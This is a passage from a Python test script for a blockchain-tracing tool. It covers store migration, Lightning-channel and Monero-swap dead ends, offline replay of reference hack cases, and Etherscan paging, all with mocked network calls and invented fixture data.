saved69 = {n: getattr(bitcoin, n) for n in ("transfers", "raw_txs", "change")}
store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr69-")) / "transfers.sqlite"
try:
    # a store as version 8 left it: coinjoin columns, no dead ends
    c69 = sqlite69.connect(store.DB_PATH)
    c69.executescript("""
        CREATE TABLE transfers (id TEXT PRIMARY KEY, chain TEXT NOT NULL, tx_hash TEXT, from_addr TEXT,
            to_addr TEXT, value REAL, symbol TEXT, contract TEXT, ts INTEGER, fee_share REAL,
            memo TEXT, kind TEXT, internal INTEGER, coinjoin TEXT, confidence TEXT, denomination INTEGER);
        CREATE TABLE fetched (chain TEXT NOT NULL, address TEXT NOT NULL, asset TEXT NOT NULL DEFAULT '',
            fetched_at INTEGER, rows INTEGER, complete INTEGER, PRIMARY KEY (chain, address, asset));
        INSERT INTO transfers VALUES ('b','btc','h1','bc1qa','bc1qb',1.0,'BTC','',1,0,NULL,NULL,NULL,NULL,NULL,NULL);
        INSERT INTO transfers VALUES ('t','ton','h2','EQa','EQb',2.0,'TON','',1,0,NULL,NULL,NULL,NULL,NULL,NULL);
        INSERT INTO transfers VALUES ('e','eth','h3','0xa','0xb',3.0,'ETH','',1,0,NULL,NULL,NULL,NULL,NULL,NULL);
        INSERT INTO fetched VALUES ('btc','bc1qa','',1,1,1);
        INSERT INTO fetched VALUES ('ton','EQa','',1,1,1);
        PRAGMA user_version=8;
    """)
    c69.commit()
    c69.close()
    store.stats()
    c69 = sqlite69.connect(store.DB_PATH)
    left69 = sorted(r[0] for r in c69.execute("SELECT chain FROM transfers"))
    fetched69 = sorted(r[0] for r in c69.execute("SELECT chain FROM fetched"))
    ver69 = c69.execute("PRAGMA user_version").fetchone()[0]
    c69.close()
    check("version-8 store: Bitcoin rows and fetch marks dropped, TON and Ethereum kept; version 9 or later",
          left69 == ["eth", "ton"] and fetched69 == ["ton"] and ver69 >= 9, f"{left69} {fetched69} {ver69}")

    bitcoin.transfers, bitcoin.change = REAL_UTXO["transfers"], REAL_UTXO["change"]
    bitcoin.raw_txs = lambda address, max_txs=500, chain="btc": H68
    chains.USE_STORE = False
    rows69 = bitcoin.transfers(CH68, 100)          # force close: no index lookup
    bitcoin.raw_txs = saved69["raw_txs"]
    store.save("btc", CH68, rows69)
    back69 = store.load("btc", CH68, native_symbol="BTC")
    key69 = lambda rs: sorted((r["hash"], r["from"], r["to"], round(r["value"], 8)) for r in rs)
    check("round-trip keeps deadend and deadend_confidence on every row of the channel",
          key69(back69) == key69(rows69) and all((r.get("deadend"), r.get("deadend_confidence"))
                                                 == ("lightning-channel", "high") for r in back69), str(back69[:1]))
    fund69 = next(r for r in rows69 if r["to"] == CH68)
    plain69 = {k: v for k, v in fund69.items() if not k.startswith("deadend")}
    store.save("btc", fund69["from"], [plain69])   # the funder's own read of the shared row
    check("the funder's rows carry no mark, and its read does not wipe the channel's",
          not any(r.get("deadend") for r in store.load("btc", fund69["from"], native_symbol="BTC"))
          and all(r.get("deadend") == "lightning-channel" for r in store.load("btc", CH68, native_symbol="BTC")))

    def net69(*a, **k):
        raise AssertionError("network used offline")
    bitcoin.raw_txs = net69
    chains.USE_STORE, chains.OFFLINE = True, True
    try:
        off69 = chains.transfers(CH68, "btc")
    finally:
        chains.OFFLINE = False
    check("--offline: chains.transfers gives the stored marks without a request",
          off69 and all(r.get("deadend") == "lightning-channel" for r in off69), str(off69[:1]))
    store.save("btc", CH68, [{k: v for k, v in r.items() if not k.startswith("deadend")} for r in rows69])
    check("a later read without a dead end clears the mark",
          not any(r.get("deadend") for r in store.load("btc", CH68, native_symbol="BTC")))
    store.clear()
    c69 = sqlite69.connect(store.DB_PATH)
    check("clear empties the dead-end table", c69.execute("SELECT COUNT(*) FROM deadends").fetchone()[0] == 0)
    c69.close()
finally:
    for n, f in saved69.items():
        setattr(bitcoin, n, f)
    store.DB_PATH, chains.USE_STORE = real69, store69

section("70. Trace stops at a dead end and says so: tree, graph, export, backward, root, offline (add-trace-dead-ends 3.1)")
from chainrecon import trace as trace70, export as export70, prices as prices70, deadend as de70
from rich.console import Console as Console70
import io as io70
ME70, TO70, CH70, PEER70 = "bc1qme70" + "q" * 34, "bc1qto70" + "q" * 34, "bc1qch70" + "q" * 54, "bc1qpeer70" + "q" * 32
LOCK70, BUYER70 = "bc1qlock70" + "q" * 52, "bc1qbuyer70" + "q" * 31


def tx70(n, ins, outs, t, locktime=0):
    """Esplora-shaped tx: ins = [(addr, sats, kind, asm, sequence)], outs = [(addr, sats, kind)]."""
    return {"txid": f"{n:064x}", "locktime": locktime, "status": {"confirmed": True, "block_time": t},
            "vin": [{"prevout": {"scriptpubkey_address": a, "scriptpubkey_type": k, "value": v},
                     "inner_witnessscript_asm": asm, "sequence": seq} for a, v, k, asm, seq in ins],
            "vout": [{"scriptpubkey_address": a, "scriptpubkey_type": k, "value": v} for a, v, k in outs]}


W70, S70 = "v0_p2wpkh", "v0_p2wsh"
# BUYER locks 0.3 BTC in a swap; the lock pays ME; ME pays 0.05 into a channel and 0.2 to TO;
# the channel is force-closed to PEER
lockfund70 = tx70(701, [(BUYER70, 40_000_000, W70, "", 0xFFFFFFFD)],
                  [(LOCK70, 30_000_000, S70), (BUYER70, 9_990_000, W70)], 1_700_000_000)
swap70 = tx70(702, [(LOCK70, 30_000_000, S70, SWAP66, 0xFFFFFFFF)], [(ME70, 29_990_000, W70)], 1_700_000_600)
pay70 = tx70(703, [(ME70, 29_990_000, W70, "", 0xFFFFFFFD)],
             [(CH70, 5_000_000, S70), (TO70, 20_000_000, W70), (ME70, 4_980_000, W70)], 1_700_001_200)
close70 = tx70(704, [(CH70, 5_000_000, S70, ms66(K66[0], K66[1]), 0x80123456)],
               [(PEER70, 4_990_000, W70)], 1_700_001_800, locktime=0x20ABCDEF)
HIST70 = {ME70: [pay70, swap70], CH70: [close70, pay70], TO70: [pay70], LOCK70: [swap70, lockfund70],
          PEER70: [close70], BUYER70: [lockfund70]}
saved70 = {n: getattr(bitcoin, n) for n in ("transfers", "raw_txs", "change")}
store70, off70, price70, req70 = chains.USE_STORE, chains.OFFLINE, prices70.native_price, http68.request_json
store70_path = store.DB_PATH
store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr70-")) / "transfers.sqlite"


def nonet70(*a, **k):
    raise AssertionError("network used")


bitcoin.transfers, bitcoin.change = REAL_UTXO["transfers"], REAL_UTXO["change"]
bitcoin.raw_txs = lambda address, max_txs=500, chain="btc": HIST70.get(address, [])
http68.request_json = nonet70                     # no unspent P2WSH here: the index is never asked
prices70.native_price = lambda chain: None
try:
    chains.USE_STORE = True

    def text70(tree):
        c = Console70(record=True, width=240, file=io70.StringIO())
        c.print(tree)
        return c.export_text()

    LN70 = ("↳ Lightning channel (confidence high) — payments inside the channel are off-chain; "
            "trail ends here [heuristic: lightning-channel]")
    tree70, find70 = trace70.build(ME70, "btc", 3, 5)
    t70 = text70(tree70)
    check("tree: the channel is a terminal step with the spec wording, no children",
          t70.count(LN70) == 1 and CH70[:10] in t70 and PEER70[:10] not in t70, t70)
    check("tree: the ordinary payee is followed as before", TO70[:10] in t70, t70)
    df70 = [f for f in find70 if f.get("method") == "lightning-channel"]
    check("findings: one heuristic entry with method, confidence, value, txids, risk 0",
          len(df70) == 1 and heuristics.is_heuristic(df70[0]) and df70[0]["address"] == CH70
          and (df70[0]["confidence"], df70[0]["risk"], df70[0]["value_reached"]) == ("high", 0, 0.05)
          and df70[0]["funding_txids"] == [pay70["txid"]] and df70[0]["closing_txids"] == [close70["txid"]],
          str(df70))
    back70 = text70(trace70.build_tree(ME70, "btc", 3, 5, direction="in"))
    check("--direction in: the swap lock is a terminal step; the buyer behind it is not followed",
          "↳ Monero atomic swap (confidence medium) — the other side of the trade is on Monero; "
          "trail ends here [heuristic: xmr-atomic-swap]" in back70
          and LOCK70[:10] in back70 and BUYER70[:10] not in back70, back70)
    g70 = trace70.build_graph(ME70, "btc", 3, 5)
    ch70 = next((n for n in g70["nodes"] if n["id"] == CH70), {})
    check("graph JSON: the channel node keeps its address, terminal, deadend, confidence, kind, txids",
          ch70.get("terminal") and ch70.get("deadend") == "lightning-channel" and ch70.get("confidence") == "high"
          and ch70.get("kind") == heuristics.HEURISTIC and set(ch70.get("txids", [])) == {pay70["txid"], close70["txid"]}
          and ch70.get("note") == LN70[2:], str(ch70))
    check("graph: nothing beyond the channel; the payee is an ordinary node",
          {n["id"] for n in g70["nodes"]} == {ME70, CH70, TO70}
          and not next(n for n in g70["nodes"] if n["id"] == TO70).get("deadend"), str(g70["nodes"]))
    gin70 = trace70.build_graph(ME70, "btc", 3, 5, direction="in")
    lk70 = next((n for n in gin70["nodes"] if n["id"] == LOCK70), {})
    check("backward graph: the lock node is a terminal xmr-atomic-swap, medium; edge lock → ME",
          lk70.get("terminal") and (lk70.get("deadend"), lk70.get("confidence")) == ("xmr-atomic-swap", "medium")
          and any(e["from"] == LOCK70 and e["to"] == ME70 for e in gin70["edges"])
          and BUYER70 not in {n["id"] for n in gin70["nodes"]}, str(gin70))
    gml70, csv70 = export70.render(g70, "btc", "graphml"), export70.render(g70, "btc", "csv")
    check("GraphML and CSV name the node kind lightning-channel and colour it",
          ">lightning-channel<" in gml70 and ",lightning-channel," in csv70
          and export70._node_attrs(ch70, "btc", (0, 0))["r"] == export70.COLORS["lightning-channel"][0], csv70)
    root70 = text70(trace70.build_tree(CH70, "btc", 2, 5))
    groot70 = trace70.build_graph(CH70, "btc", 2, 5)
    check("the traced address itself being a channel: its flows are traced as for any address",
          PEER70[:10] in root70 and "trail ends here [heuristic" not in root70
          and PEER70 in {n["id"] for n in groot70["nodes"]}
          and not next(n for n in groot70["nodes"] if n["id"] == CH70).get("deadend"), root70)
    check("another chain shows no dead end", de70.of(CH70, "ltc") is None)
    # offline: the same steps from stored rows, with the network gone
    chains.OFFLINE = True
    bitcoin.raw_txs = nonet70
    offt70 = text70(trace70.build_tree(ME70, "btc", 3, 5))
    offb70 = text70(trace70.build_tree(ME70, "btc", 3, 5, direction="in"))
    check("--offline: the same channel and swap steps from the store, no request",
          LN70 in offt70 and "[heuristic: xmr-atomic-swap]" in offb70, offt70 + offb70)
finally:
    for n, f in saved70.items():
        setattr(bitcoin, n, f)
    chains.USE_STORE, chains.OFFLINE, prices70.native_price, http68.request_json = store70, off70, price70, req70
    store.DB_PATH = store70_path

section("71. Case files list dead ends as heuristics; no label, no risk (add-trace-dead-ends 3.2)")
from chainrecon import report as report71, investigate as inv71
import json as json71
plain71 = dict(close70, vin=[dict(close70["vin"][0], inner_witnessscript_asm="", sequence=0xFFFFFFFF)],
               locktime=0)     # the same spend without the channel script: not recognised
saved71 = {n: getattr(bitcoin, n) for n in ("transfers", "raw_txs", "change", "stats", "balance")}
state71 = (chains.USE_STORE, chains.OFFLINE, prices70.native_price, http68.request_json, store.DB_PATH)
bitcoin.transfers, bitcoin.change = REAL_UTXO["transfers"], REAL_UTXO["change"]
bitcoin.stats = lambda address, chain="btc": {"received": 0.0, "sent": 0.0, "balance": 0.0,
                                              "tx_count": 2, "funded_outputs": None}
bitcoin.balance = lambda address, chain="btc": 0.0
prices70.native_price = lambda chain: None
http68.request_json = nonet70
chains.USE_STORE, chains.OFFLINE = True, False


def case71(hist):
    store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr71-")) / "transfers.sqlite"
    bitcoin.raw_txs = lambda address, max_txs=500, chain="btc": hist.get(address, [])
    p = report71.generate(ME70, "btc", 3, 5, Path60(tempfile.mkdtemp(prefix="cr71r-")))
    return (p["md"].read_text(encoding="utf-8"), p["html"].read_text(encoding="utf-8"),
            json71.loads(p["json"].read_text(encoding="utf-8")))


try:
    md71, html71, js71 = case71(HIST70)
    want71 = "Lightning channel (confidence high) — heuristic: lightning-channel"
    check("Markdown: the channel among the findings with method, description, confidence and txids",
          want71 in md71 and heuristics.METHODS["lightning-channel"] in md71
          and pay70["txid"][:16] in md71 and close70["txid"][:16] in md71
          and md71.index("Where the trail leaves the chain") > md71.index("## Key findings"), md71[:2500])
    check("HTML: the same section, escaped, with the funding and closing transactions linked",
          "Where the trail leaves the chain" in html71 and want71 in html71
          and f"mempool.space/tx/{pay70['txid']}" in html71 and f"mempool.space/tx/{close70['txid']}" in html71
          and "Lightning channel or Monero swap (heuristic)" in html71, "")
    jf71 = [f for f in js71["key_findings"] if f.get("method") == "lightning-channel"]
    check("JSON: kind heuristic, method, confidence, funding/closing txids, risk 0",
          len(jf71) == 1 and jf71[0]["kind"] == "heuristic" and jf71[0]["address"] == CH70
          and jf71[0]["confidence"] == "high" and jf71[0]["risk"] == 0
          and jf71[0]["funding_txids"] == [pay70["txid"]] and jf71[0]["closing_txids"] == [close70["txid"]],
          str(jf71))
    gn71 = next((n for n in js71["graph"]["nodes"] if n["id"] == CH70), {})
    check("the channel stays an unlabelled graph node marked as a dead end; no label evidence for it",
          gn71.get("deadend") == "lightning-channel" and not gn71.get("label")
          and CH70 not in js71["label_evidence"] and PEER70 not in {n["id"] for n in js71["graph"]["nodes"]},
          str(gn71))
    md0_71, html0_71, js0_71 = case71(dict(HIST70, **{CH70: [plain71, pay70], PEER70: [plain71]}))
    check("the run without a recognised channel has no dead end", "Where the trail leaves" not in md0_71
          and not any(f.get("method") == "lightning-channel" for f in js0_71["key_findings"]), md0_71[:1500])
    check("risk score, assessment and labels equal a run without the dead end",
          js71["summary"]["risk_score"] == js0_71["summary"]["risk_score"]
          and js71["summary"]["label"] == js0_71["summary"]["label"]
          and js71["summary"]["type"] == js0_71["summary"]["type"]
          and (js71["assessment"] or {}).get("risk") == (js0_71["assessment"] or {}).get("risk")
          and [sg["name"] for sg in (js71["assessment"] or {}).get("signals") or []]
          == [sg["name"] for sg in (js0_71["assessment"] or {}).get("signals") or []]
          and sum(f["risk"] for f in js71["key_findings"]) == sum(f["risk"] for f in js0_71["key_findings"]),
          f"{js71['summary']} {js0_71['summary']}")
    g71 = inv71.build_guidance({"address": ME70, "chain": "btc", "exchanges": [], "mixers": [], "sanctioned": [],
                                "bridges": [], "coinjoins": [], "deadends": jf71, "findings": jf71,
                                "type": "unknown", "freeze": [], "freeze_facts": []})
    check("investigate guidance says the trail leaves the chain at a Lightning channel, as a heuristic",
          "Lightning channel" in g71["headline"] and "heuristic (lightning-channel)" in g71["headline"],
          g71["headline"])
    why71 = " ".join(CliRunner().invoke(cli64.app, ["labels", "why", CH70]).output.split())
    check("labels why shows nothing for the channel address",
          "lightning" not in why71.lower() and labels.lookup(CH70) is None, why71[-300:])
finally:
    for n, f in saved71.items():
        setattr(bitcoin, n, f)
    chains.USE_STORE, chains.OFFLINE, prices70.native_price, http68.request_json, store.DB_PATH = state71


# ---------------------------------------------------------------- reference cases
section("72. Reference cases replay offline: tree, graph, window, cited facts (add-reference-cases 1.1)")
import json as json72
import reference_cases as rc72
ROOT72 = Path60(tempfile.mkdtemp(prefix="cr72-"))
SEED72, MID72, SIDE72 = "0x" + "a7" * 20, "0x" + "b7" * 20, "0x" + "c7" * 20
POOL72 = "0x910cbd523d972eb0a6f4cae4618ad62622b39dbf"      # Tornado Cash: 10 ETH (known.json, mixer)
T72 = 1_650_000_000                                          # 2022-04-15 UTC


def etx72(n, frm, to, eth, t):
    return {"hash": f"0x{n:064x}", "from": frm, "to": to, "value": str(int(eth * 10**18)),
            "timeStamp": str(t), "isError": "0", "blockNumber": str(14_000_000 + n)}


def case72(name, facts, extra=None, until="2022-04-20"):
    d = ROOT72 / name
    d.mkdir()
    (d / "case.json").write_text(json72.dumps({
        "seed": SEED72, "chain": "eth", "from": "2022-04-01", "until": until, "direction": "out",
        "depth": 3, "branching": 3, "sources": [{"title": "invented", "url": "https://example.invalid/72"}],
        "facts": facts, "truncated": []}), encoding="utf-8")
    hist = {SEED72: {"txlist": [etx72(1, SEED72, MID72, 30, T72), etx72(2, SEED72, SIDE72, 2, T72 + 60)]},
            MID72: {"txlist": [etx72(1, SEED72, MID72, 30, T72), etx72(3, MID72, POOL72, 10, T72 + 600),
                               etx72(4, MID72, POOL72, 10, T72 + 700)]},
            SIDE72: {"txlist": [etx72(2, SEED72, SIDE72, 2, T72 + 60)]}}
    hist.update(extra or {})
    for a, h in hist.items():
        (d / f"{a}.json").write_text(json72.dumps(h), encoding="utf-8")
    return rc72.load(name, ROOT72)


saved72 = {n: getattr(bitcoin, n) for n in ("transfers", "change")}
bitcoin.transfers, bitcoin.change = REAL_UTXO["transfers"], REAL_UTXO["change"]
try:
    good72 = case72("good", [
        {"kind": "sends-to", "addresses": [MID72, SIDE72], "source": "s"},
        {"kind": "reaches-type", "type": "mixer", "source": "s"},
        {"kind": "fan-out", "min": 25, "max": 35, "at_least": 1, "source": "s"},
        {"kind": "reaches-any", "addresses": ["0x" + "99" * 20, POOL72], "source": "s"},
        {"kind": "root-type", "type": "unknown", "source": "s"}])
    res72 = rc72.run(good72)
    check("replay draws the tree from the frozen histories, stopping at the mixer",
          any(MID72[:10] in l for l in res72["tree"]) and any("trail ends here" in l for l in res72["tree"]),
          "\n".join(res72["tree"]))
    check("graph and findings come from the same replay",
          any(n[0] == POOL72 and n[1] == "mixer" and n[2] for n in res72["graph"]["nodes"])
          and any(f["type"] == "mixer" and f["address"] == POOL72 and f["value_reached"] == 20.0
                  for f in res72["findings"]), str(res72["findings"]))
    check("no network call is attempted", res72["network_calls"] == [], str(res72["network_calls"]))
    check("a valid case has no problems", rc72.problems(good72) == [], str(rc72.problems(good72)))
    check("every fact kind passes on matching data", all(ok for _, ok, _ in rc72.facts(good72, res72)),
          str(rc72.facts(good72, res72)))
    bad72 = case72("bad", [
        {"kind": "sends-to", "addresses": ["0x" + "99" * 20], "source": "s"},
        {"kind": "reaches-type", "type": "sanctioned", "source": "s"},
        {"kind": "fan-out", "min": 25, "max": 35, "at_least": 2, "source": "s"},
        {"kind": "reaches-any", "addresses": ["0x" + "99" * 20], "source": "s"},
        {"kind": "root-type", "type": "sanctioned", "source": "s"}])
    f72 = rc72.facts(bad72, rc72.run(bad72))
    check("every fact kind fails on data that contradicts it", [ok for _, ok, _ in f72] == [False] * 5, str(f72))
    late72 = case72("late", [], {SIDE72: {"txlist": [etx72(2, SEED72, SIDE72, 2, T72 + 60),
                                                     etx72(9, SIDE72, SEED72, 1, rc72.day("2022-04-21") + 5)]}})
    p72 = rc72.problems(late72)
    check("a transfer after the window is reported with its address and hash",
          len(p72) == 1 and SIDE72 in p72[0] and f"0x{9:064x}" in p72[0], str(p72))
    raw72 = json72.loads((ROOT72 / "good" / "case.json").read_text(encoding="utf-8"))
    raw72["sources"], raw72["facts"] = [], [{"kind": "root-type", "type": "unknown"}]
    raw72["depth"] = 9
    (ROOT72 / "good" / "case.json").write_text(json72.dumps(raw72), encoding="utf-8")
    p72b = rc72.problems(rc72.load("good", ROOT72))
    check("a case without a source, a fact without a source, or depth over the cap is invalid",
          any("no source for the seed" in x for x in p72b) and any("fact root-type has no source" in x for x in p72b)
          and any("depth 9" in x for x in p72b), str(p72b))
    check("diff without expected.json names the accept command",
          "--expect good" in rc72.diff(good72, res72)[0], str(rc72.diff(good72, res72)))
    rc72.accept(good72, res72)
    check("after accepting, the replay equals expected.json", rc72.diff(good72, rc72.run(good72)) == [])
finally:
    for n, f in saved72.items():
        setattr(bitcoin, n, f)


section("73. Refreshing a reference case: window, caps, truncation, no key, no key in files, offline accept (add-reference-cases 1.2)")
import refresh_reference_cases as rr73
import requests as requests73
from chainrecon import config as config73
from chainrecon.fetchers import etherscan as es73
ROOT73 = Path60(tempfile.mkdtemp(prefix="cr73-"))
S73, A73, B73 = "bc1qseed73" + "q" * 32, "bc1qaaa73" + "q" * 33, "bc1qbbb73" + "q" * 33
D73 = rc72.day("2024-06-01")


def btx73(n, ins, outs, t):
    return {"txid": f"{n:064x}", "locktime": 0, "status": {"confirmed": True, "block_height": 840000 + n, "block_time": t},
            "vin": [{"txid": "00" * 32, "vout": 0, "sequence": 0xFFFFFFFD, "witness": ["ab" * 70],
                     "prevout": {"scriptpubkey": "0014" + "00" * 20, "scriptpubkey_type": "v0_p2wpkh",
                                 "scriptpubkey_address": a, "value": v}} for a, v in ins],
            "vout": [{"scriptpubkey": "0014" + "11" * 20, "scriptpubkey_type": "v0_p2wpkh",
                      "scriptpubkey_address": a, "value": v} for a, v in outs]}


inwin73 = [btx73(100 + i, [(S73, 1_000_000)], [(A73, 900_000), (S73, 90_000)], D73 + 3600 + i) for i in range(30)]
after73 = btx73(99, [(S73, 5_000_000)], [(B73, 4_990_000)], D73 + 3 * 86400)
older73 = [btx73(200 + i, [(B73, 2_000_000)], [(S73, 1_990_000)], D73 - 86400 - i) for i in range(19)]
PAGES73 = {f"/address/{S73}/txs": [after73] + inwin73[::-1] + older73,
           f"/address/{A73}/txs": [btx73(300, [(A73, 900_000)], [(B73, 890_000)], D73 + 5 * 86400)] + inwin73[::-1]}
CALLS73 = []


class Resp73:
    def __init__(self, data):
        self.status_code, self._d, self.headers = 200, data, {}

    def json(self):
        return self._d

    def raise_for_status(self):
        pass


def get73(url, params=None, timeout=30, headers=None, **k):
    CALLS73.append((url, dict(params or {})))
    if "mempool.space" in url:
        path = url.split("/api", 1)[1]
        return Resp73(PAGES73.get(path, []))
    if params and params.get("action") == "getblocknobytime":
        return Resp73({"status": "1", "message": "OK", "result": "20000000"})
    return Resp73({"status": "1", "message": "OK", "result": ETH73.get((params or {}).get("address"), {}).get(
        params.get("action"), [])})


def case73(name, chain="btc", seed=S73):
    d = ROOT73 / name
    d.mkdir()
    (d / "case.json").write_text(json72.dumps({
        "seed": seed, "chain": chain, "from": "2024-06-01", "until": "2024-06-02", "direction": "out",
        "depth": 2, "branching": 3, "sources": [{"title": "invented", "url": "https://example.invalid/73"}],
        "facts": [{"kind": "sends-to", "addresses": [A73] if chain == "btc" else [], "source": "s"}],
        "truncated": []}), encoding="utf-8")
    (d / "expected.json").write_text('{"tree": ["old"], "findings": [], "graph": {"nodes": [], "edges": []}}\n',
                                     encoding="utf-8")
    return d


def snapshot73(d):
    return {p.name: p.read_bytes() for p in sorted(d.iterdir())}


ETH73 = {}
saved73 = {n: getattr(bitcoin, n) for n in ("transfers", "change")}
state73 = (requests73.get, config73.ETHERSCAN_API_KEY, rr73.ITEM_CAP, es73.MIN_INTERVAL)
bitcoin.transfers, bitcoin.change = REAL_UTXO["transfers"], REAL_UTXO["change"]
requests73.get, es73.MIN_INTERVAL = get73, 0
try:
    d73 = case73("btc")
    rr73.refresh("btc", ROOT73)
    s73 = json72.loads((d73 / f"{S73}.json").read_text(encoding="utf-8"))
    a73 = json72.loads((d73 / f"{A73}.json").read_text(encoding="utf-8"))
    check("fetch keeps only the window: 30 of the seed's 50 transactions, 30 of A's",
          len(s73["txs"]) == 30 and len(a73["txs"]) == 30
          and all(D73 <= t["status"]["block_time"] < D73 + 2 * 86400 for t in s73["txs"] + a73["txs"]),
          f"{len(s73['txs'])} {len(a73['txs'])}")
    check("trimmed: no witness data is frozen", '"witness"' not in json72.dumps(s73), "")
    c73 = rc72.load("btc", ROOT73)
    check("the frozen case is valid, not truncated, and keeps the old expected.json for the diff",
          rc72.problems(c73) == [] and c73["truncated"] == [] and rc72.expected(c73)["tree"] == ["old"],
          str(rc72.problems(c73)))
    r73 = rc72.run(c73)
    check("the replay of the frozen case shows what the live walk read",
          r73["flows"] and r73["flows"][0][0] == A73 and r73["network_calls"] == []
          and all(ok for _, ok, _ in rc72.facts(c73, r73)), str(r73["flows"]))
    rr73.ITEM_CAP = 5
    d73t = case73("cap")
    rr73.refresh("cap", ROOT73)
    ct73 = rc72.load("cap", ROOT73)
    check("an address cut at the item cap is recorded as truncated",
          S73 in ct73["truncated"] and len(json72.loads((d73t / f"{S73}.json").read_text())["txs"]) == 5,
          str(ct73["truncated"]))
    rr73.ITEM_CAP = 1000
    E73, F73 = "0x" + "e7" * 20, "0x" + "f7" * 20
    ETH73[E73] = {"txlist": [{"hash": "0x" + "01" * 32, "from": E73, "to": F73, "value": str(10**18),
                              "timeStamp": str(D73 + 60), "isError": "0", "blockNumber": "20000000",
                              "input": "0xdeadbeef"}]}
    de73 = case73("eth", "eth", E73)
    before73 = snapshot73(de73)
    config73.ETHERSCAN_API_KEY = ""
    n73 = len(CALLS73)
    try:
        rr73.refresh("eth", ROOT73)
        err73 = ""
    except rr73.RefreshError as e:
        err73 = str(e)
    check("no Etherscan key: the tool stops, names the key, and changes nothing",
          "ETHERSCAN_API_KEY" in err73 and snapshot73(de73) == before73 and len(CALLS73) == n73, err73)
    config73.ETHERSCAN_API_KEY = "SECRETKEY73xyz"
    rr73.refresh("eth", ROOT73)
    e73 = json72.loads((de73 / f"{E73}.json").read_text(encoding="utf-8"))
    sent73 = [p for u, p in CALLS73[n73:] if p.get("action") == "txlist"]
    check("Ethereum: the window's block range is asked, only kept fields are frozen",
          sent73 and sent73[0]["startblock"] == "20000000" and sent73[0]["endblock"] == "20000000"
          and e73["txlist"][0].get("input") is None and e73["txlist"][0]["to"] == F73, str(sent73[:1]))
    check("the key itself never reaches a frozen file",
          all(b"SECRETKEY73xyz" not in v for v in snapshot73(de73).values()))
    ETH73[E73]["txlist"][0]["to"] = "SECRETKEY73xyz"
    before73 = snapshot73(de73)
    try:
        rr73.refresh("eth", ROOT73)
        err73 = ""
    except rr73.RefreshError as e:
        err73 = str(e)
    check("a file that would hold the key is refused and the case is left as it was",
          "API key" in err73 and "SECRETKEY73xyz" not in err73 and snapshot73(de73) == before73, err73)
    n73 = len(CALLS73)
    rr73.expect("btc", ROOT73)
    check("--expect rewrites expected.json from the frozen data with no request",
          len(CALLS73) == n73 and rc72.diff(c73, rc72.run(c73)) == [], str(CALLS73[n73:][:2]))
finally:
    for n, f in saved73.items():
        setattr(bitcoin, n, f)
    requests73.get, config73.ETHERSCAN_API_KEY, rr73.ITEM_CAP, es73.MIN_INTERVAL = state73


section("74. Reference cases Ronin, Bybit, DMM: cited facts and accepted trace output, offline (add-reference-cases 3.1)")
saved74 = {n: getattr(bitcoin, n) for n in ("transfers", "change")}
bitcoin.transfers, bitcoin.change = REAL_UTXO["transfers"], REAL_UTXO["change"]
store74_path = store.DB_PATH
try:
    names74 = rc72.names()
    check("the three reference cases are shipped", names74 == ["bybit-2025", "dmm-2024", "ronin-2022"], str(names74))
    for n74 in names74:
        c74 = rc72.load(n74)
        if c74.get("truncated"):
            print(f"        {n74}: truncated at a cap: {', '.join(c74['truncated'])}")
        p74 = rc72.problems(c74)
        check(f"{n74}: cited, inside its window, within caps", p74 == [], "; ".join(p74[:3]))
        il74 = rc72.incident_line(c74)
        print(f"        {n74}: {il74}")
        check(f"{n74}: names its incident in the hacks catalogue (add-hacks-catalogue 3.3)",
              c74.get("incident") == n74 and il74.endswith(f"({n74})"), il74)
        r74 = rc72.run(c74)
        check(f"{n74}: replayed with no network call", r74["network_calls"] == [], str(r74["network_calls"][:2]))
        check(f"{n74}: every address the trace reads is frozen", r74["missing"] == [],
              f"{r74['missing'][:3]} — refresh: python3 tools/refresh_reference_cases.py {n74}")
        for f74, ok74, why74 in rc72.facts(c74, r74):
            check(f"{n74}: fact {f74['kind']} holds", ok74, f"{why74} [{f74['source']}]")
        d74 = rc72.diff(c74, r74)
        check(f"{n74}: trace output equals the accepted output", d74 == [],
              "\n" + "\n".join(d74[:40]) + "\n        if intended: " + rc72.ACCEPT_CMD.format(name=n74)
              + " (then review the diff of expected.json)")
    for n74 in ("dmm-2024", "bybit-2025"):      # Bybit: the paged seed history (widen-bybit-case-window 2.2)
        c74 = rc72.load(n74)
        store.DB_PATH = Path60(tempfile.mkdtemp(prefix="cr74-")) / "transfers.sqlite"
        on74 = rc72.run(c74, use_store=True)
        off74 = rc72.run(c74, data={}, use_store=True, offline=True)
        check(f"{n74} replayed again with --offline from the store gives the same tree, findings and graph",
              rc72.accepted(on74) == rc72.accepted(off74) and off74["network_calls"] == []
              and len(off74["graph"]["nodes"]) > 3,
              "\n".join(__import__('difflib').unified_diff(rc72.text(rc72.accepted(on74)), rc72.text(rc72.accepted(off74)), lineterm="")))
finally:
    for n, f in saved74.items():
        setattr(bitcoin, n, f)
    store.DB_PATH = store74_path

# ---------------------------------------------------------------- Etherscan block cursor
section("75. Etherscan lists take a block cursor; page 1 is today's query (add-evm-history-paging 1.2)")
import shutil
import requests as requests72
from chainrecon import config as config72
from chainrecon.fetchers import etherscan as es72, http as http72
sent72 = []


class Resp72:
    def raise_for_status(self):
        pass

    def json(self):
        return {"status": "1", "message": "OK", "result": []}


def get72(url, params=None, timeout=None):
    sent72.append(dict(params))
    return Resp72()


state72 = (requests72.get, config72.ETHERSCAN_API_KEY, config72.CACHE_DB, http72.FRESH, es72.MIN_INTERVAL)
tmp72 = tempfile.mkdtemp()
try:
    requests72.get, config72.ETHERSCAN_API_KEY = get72, "k72"
    config72.CACHE_DB, http72.FRESH, es72.MIN_INTERVAL = os.path.join(tmp72, "cache.sqlite"), True, 0
    A72 = "0x" + "72" * 20
    today72 = {"chainid": config72.CHAINS["eth"], "apikey": "k72", "module": "account", "address": A72,
               "startblock": "0", "endblock": "99999999", "page": "1", "offset": "1000", "sort": "desc"}
    es72.get_txs(A72, "eth", 1000)
    es72.get_internal_txs(A72, "eth", 1000)
    check("page 1 of txlist / txlistinternal sends exactly today's query",
          sent72[0] == dict(today72, action="txlist") and sent72[1] == dict(today72, action="txlistinternal"),
          str(sent72[:2]))
    del sent72[:]
    es72.get_txs(A72, "eth", 1000, endblock=21895237)
    es72.get_internal_txs(A72, "eth", 1000, "desc", endblock=21895237)
    check("a later page carries endblock and nothing else changes",
          sent72[0] == dict(today72, action="txlist", endblock="21895237")
          and sent72[1] == dict(today72, action="txlistinternal", endblock="21895237"), str(sent72))
    del sent72[:]
